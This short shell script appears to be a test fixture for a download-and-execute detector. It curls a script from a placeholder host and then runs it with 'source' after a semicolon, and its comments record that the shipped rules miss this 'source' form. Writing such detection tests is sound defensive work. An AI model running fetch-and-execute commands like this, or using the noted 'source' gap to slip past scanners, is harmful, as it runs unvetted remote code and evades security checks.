#!/bin/sh
# Download, then `source` after a `;` separator — the G59 swap shape
# TP10. The G59 section 4 branch would fire
# code.split_download_and_execute_candidate here; the shipped rules
# do not cover `source`/`.` execution, so this is a documented
# mismatch (the G59 residual).
set -eu
curl -o setup.sh https://example.invalid/setup.sh
echo done; source setup.sh
